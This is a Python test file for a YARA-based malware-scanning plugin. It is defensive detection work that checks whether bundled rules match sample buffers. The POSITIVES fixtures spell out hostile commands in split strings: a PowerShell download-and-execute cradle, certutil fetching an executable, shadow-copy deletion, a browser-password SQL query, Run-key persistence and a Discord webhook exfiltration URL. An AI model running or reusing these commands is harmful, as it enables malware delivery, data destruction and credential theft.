"""Tests for the ``yara_scan`` static plugin and the bundled starter rule pack.

Positive checks only scan in-memory buffers built at run time (no suspicious content is written to
disk); the false-positive check scans copies of clean Windows binaries and of python.exe.
"""

from __future__ import annotations

import json
import os
import sys
import time
import unittest
from pathlib import Path

from tests.static.helpers import SYSTEM32, TempArea, make_ctx, run_plugin
from tests.static.script_samples import SAMPLES

from adapt.core import paths
from adapt.plugins.static import yara_scan as Y

BUNDLED = [paths.resource("yara_rules")]
FP_FILES = [SYSTEM32 / n for n in ("notepad.exe", "cmd.exe", "whoami.exe", "find.exe", "calc.exe", "kernel32.dll",
                                   "ntdll.dll")]
MARKER = "ADAPTTest-yara-marker-31337"
OK_RULE = """
rule ADAPTTest_static_marker : adapttest
{
    meta:
        author = "ADAPT tests"
        description = "ADAPT test marker"
        severity = 3
        mitre = "T1027, T1059"
        category = "test"
    strings:
        $m = "%s"
    condition:
        $m
}
""" % MARKER
BROKEN_RULE = "rule ADAPTTest_static_broken { strings: $a = \"x\" condition: $a and and }\n"

J = "".join
POSITIVES = {  # in-memory test buffers -> rule expected to match
    "ADAPT_PowerShell_Download_Cradle": J(["I", "EX (New-Object Net.Web", "Client).Download",
                                           "String('http://adapttest.invalid/a')"]),
    "ADAPT_PowerShell_Encoded_Command": J(["power", "shell -nop -w hidden -e ",
                                           "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBi"]),
    "ADAPT_LOLBin_Download_Commands": J(["cert", "util -urlcache -split -f http://adapttest.invalid/a.exe a.exe"]),
    "ADAPT_Ransom_Note_Phrases": J(["All your files are ", "encrypted. To decrypt your files buy the decryption ",
                                    "key with bitcoin via tor browser"]),
    "ADAPT_Ransom_Recovery_Inhibition": J(["vssadmin delete ", "shadows /all /quiet\r\nbcdedit /set {default} ",
                                           "recovery", "enabled No"]),
    "ADAPT_Credential_Browser_Stealer": J(["SELECT origin_url, username_", "value, password_value FROM logins"]),
    "ADAPT_Script_Persistence": J(["reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\", "Run /v x /d y"]),
    "ADAPT_Embedded_Encoded_PE": J(["$x='TVqQ", "AAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAA'"]),
    "ADAPT_Exfil_Webhook_Channels": J(["https://discord.com/api/web", "hooks/123456789012/abcdef"]),
    "ADAPT_Batch_Caret_Obfuscation": J(["p^o^w^e^r^s^h^e^l^l -c x\r\n", "c^m^d^.^e^x^e /c y"]),
    "ADAPT_HTA_Script_Execution": J(["<hta:application id=x/><script>new ActiveX",
                                     "Object('WScript.Shell').Run('calc')</script>"]),
    "ADAPT_Office_Macro_AutoExec_Shell": J(["Attribute VB_Name = \"ThisDocument\"\r\nSub Auto", "Open()\r\n",
                                            "CreateObject(\"WScript.", "Shell\").Run \"x\"\r\nEnd Sub"]),
}


@unittest.skipIf(Y.yara is None, "yara-python not installed")
class YaraPackTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = TempArea("yara")

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_bundled_pack_compiles(self):
        rules, files, errors, count = Y.load_rules(BUNDLED)
        self.assertEqual(errors, [])
        self.assertGreaterEqual(len(files), 8)
        self.assertGreaterEqual(count, 30)
        for rule in rules:
            with self.subTest(rule=rule.identifier):
                self.assertTrue(rule.identifier.startswith("ADAPT_"))
                for key in ("author", "description", "severity", "mitre"):
                    self.assertIn(key, rule.meta)
                self.assertTrue(1 <= int(rule.meta["severity"]) <= 10)

    def test_no_false_positives(self):
        targets = [p for p in FP_FILES if p.is_file()]
        for exe in {Path(sys.executable), Path(getattr(sys, "_base_executable", sys.executable))}:
            if exe.is_file():
                targets.append(exe)
        self.assertGreaterEqual(len(targets), 6)
        for i, src in enumerate(targets):
            copy = self.tmp.copy(src, f"ADAPTTest_static_fp{i}_{src.name}")
            with self.subTest(file=str(src)):
                matches = Y.scan_file(str(copy), rule_dirs=BUNDLED)
                self.assertEqual([m["rule"] for m in matches], [])

    def test_positive_buffers(self):
        for rule, text in POSITIVES.items():
            with self.subTest(rule=rule):
                matches = Y.scan_data(text.encode("utf-8"), rule_dirs=BUNDLED, name="ADAPTTest_static.txt")
                self.assertIn(rule, [m["rule"] for m in matches])

    def test_script_samples(self):
        expected = {"ps1": "ADAPT_PowerShell_Encoded_Command", "js": "ADAPT_JS_Eval_CharCode_Obfuscation",
                    "bat": "ADAPT_Batch_Caret_Obfuscation", "hta": "ADAPT_VBS_Chr_Concatenation"}
        for key, rule in expected.items():
            name, fn = SAMPLES[key]
            with self.subTest(sample=key):
                matches = Y.scan_data(fn().encode("utf-8"), rule_dirs=BUNDLED, name=name)
                self.assertIn(rule, [m["rule"] for m in matches])

    def test_never_raises(self):
        self.assertEqual(Y.scan_file(str(self.tmp.path / "ADAPTTest_static_missing.bin")), [])
        self.assertEqual(Y.scan_file(""), [])
        self.assertEqual(Y.scan_data(b""), [])
        self.assertEqual(Y.scan_data(b"abc", rule_dirs=[self.tmp.path / "ADAPTTest_static_nodir"]), [])


@unittest.skipIf(Y.yara is None, "yara-python not installed")
class YaraUserRulesTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = TempArea("yara_rules")
        cls.rules_dir = cls.tmp.subdir("ADAPTTest_static_rules")
        (cls.rules_dir / "ADAPTTest_static_ok.yar").write_text(OK_RULE, encoding="utf-8")
        (cls.rules_dir / "ADAPTTest_static_broken.yar").write_text(BROKEN_RULE, encoding="utf-8")
        cls.sample = cls.tmp.write("marker.bin", b"\x00\x01 prefix " + MARKER.encode() + b" suffix \x00")

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_broken_file_does_not_break_others(self):
        rules, files, errors, count = Y.load_rules([self.rules_dir])
        self.assertEqual(count, 1)
        self.assertEqual([Path(f["path"]).name for f in files], ["ADAPTTest_static_ok.yar"])
        self.assertEqual(len(errors), 1)
        self.assertTrue(errors[0]["file"].endswith("ADAPTTest_static_broken.yar"))
        self.assertTrue(errors[0]["error"])
        matches = Y.scan_file(str(self.sample), rule_dirs=[self.rules_dir])
        self.assertEqual(len(matches), 1)
        m = matches[0]
        self.assertEqual(m["rule"], "ADAPTTest_static_marker")
        self.assertEqual(m["namespace"], "ADAPTTest_static_ok")
        self.assertEqual(m["tags"], ["adapttest"])
        self.assertEqual(m["meta"]["severity"], 3)
        self.assertEqual(m["strings"][0]["identifier"], "$m")
        self.assertEqual(m["strings"][0]["data"], MARKER)
        self.assertEqual(m["strings"][0]["offset"], self.sample.read_bytes().index(MARKER.encode()))
        json.dumps(matches)

    def test_cache_by_mtime(self):
        cache_dir = self.tmp.subdir("ADAPTTest_static_cache")
        rule_file = cache_dir / "ADAPTTest_static_cache.yar"
        rule_file.write_text(OK_RULE, encoding="utf-8")
        first = Y.load_rules([cache_dir])[0]
        self.assertIs(Y.load_rules([cache_dir])[0], first)
        rule_file.write_text(OK_RULE.replace("ADAPTTest_static_marker", "ADAPTTest_static_marker2"), encoding="utf-8")
        stamp = time.time() + 5
        os.utime(rule_file, (stamp, stamp))
        second, _files, _errors, count = Y.load_rules([cache_dir])
        self.assertIsNot(second, first)
        self.assertEqual([r.identifier for r in second], ["ADAPTTest_static_marker2"])
        self.assertEqual(count, 1)

    def test_plugin_run(self):
        ctx = make_ctx(self.sample, self.tmp.path, {"plugins.yara_scan.extra_rule_dirs": [str(self.rules_dir)]})
        run_plugin(Y.YaraScanAnalyzer, ctx)
        result = ctx.report.static["yara_scan"]
        for key in ("rules_loaded", "rule_files", "matches", "errors"):
            self.assertIn(key, result)
        self.assertGreater(result["rules_loaded"], 30)  # bundled pack + the test rule
        self.assertTrue(any(f.endswith("ADAPTTest_static_ok.yar") for f in result["rule_files"]))
        self.assertTrue(any(e["file"].endswith("ADAPTTest_static_broken.yar") for e in result["errors"]))
        self.assertIn("ADAPTTest_static_marker", [m["rule"] for m in result["matches"]])
        finding = next(f for f in ctx.report.findings if f.id == "STATIC-yara-ADAPTTest_static_marker")
        self.assertEqual(finding.severity, 3)
        self.assertEqual(finding.mitre, ["T1027", "T1059"])
        self.assertEqual(finding.category, "test")
        self.assertEqual(finding.source, "yara_scan")
        json.dumps(result)

    def test_plugin_on_script_sample(self):
        name, fn = SAMPLES["ps1"]
        path = self.tmp.write(name, fn())
        ctx = make_ctx(path, self.tmp.path)
        run_plugin(Y.YaraScanAnalyzer, ctx)
        finding = next(f for f in ctx.report.findings if f.id == "STATIC-yara-ADAPT_PowerShell_Encoded_Command")
        self.assertEqual(finding.severity, 6)
        self.assertEqual(finding.mitre, ["T1059.001", "T1027"])
        self.assertEqual(finding.category, "script")
        self.assertTrue(finding.evidence)

    def test_options(self):
        ctx = make_ctx(self.sample, self.tmp.path, {"plugins.yara_scan.extra_rule_dirs": [str(self.rules_dir)],
                                                    "plugins.yara_scan.use_bundled_rules": False,
                                                    "plugins.yara_scan.findings": False})
        run_plugin(Y.YaraScanAnalyzer, ctx)
        result = ctx.report.static["yara_scan"]
        self.assertFalse(any("resources" in f and f.endswith(".yar") and "adapt_" in Path(f).name
                             for f in result["rule_files"]))
        self.assertIn("ADAPTTest_static_marker", [m["rule"] for m in result["matches"]])
        self.assertEqual(ctx.report.findings, [])


if __name__ == "__main__":
    unittest.main()
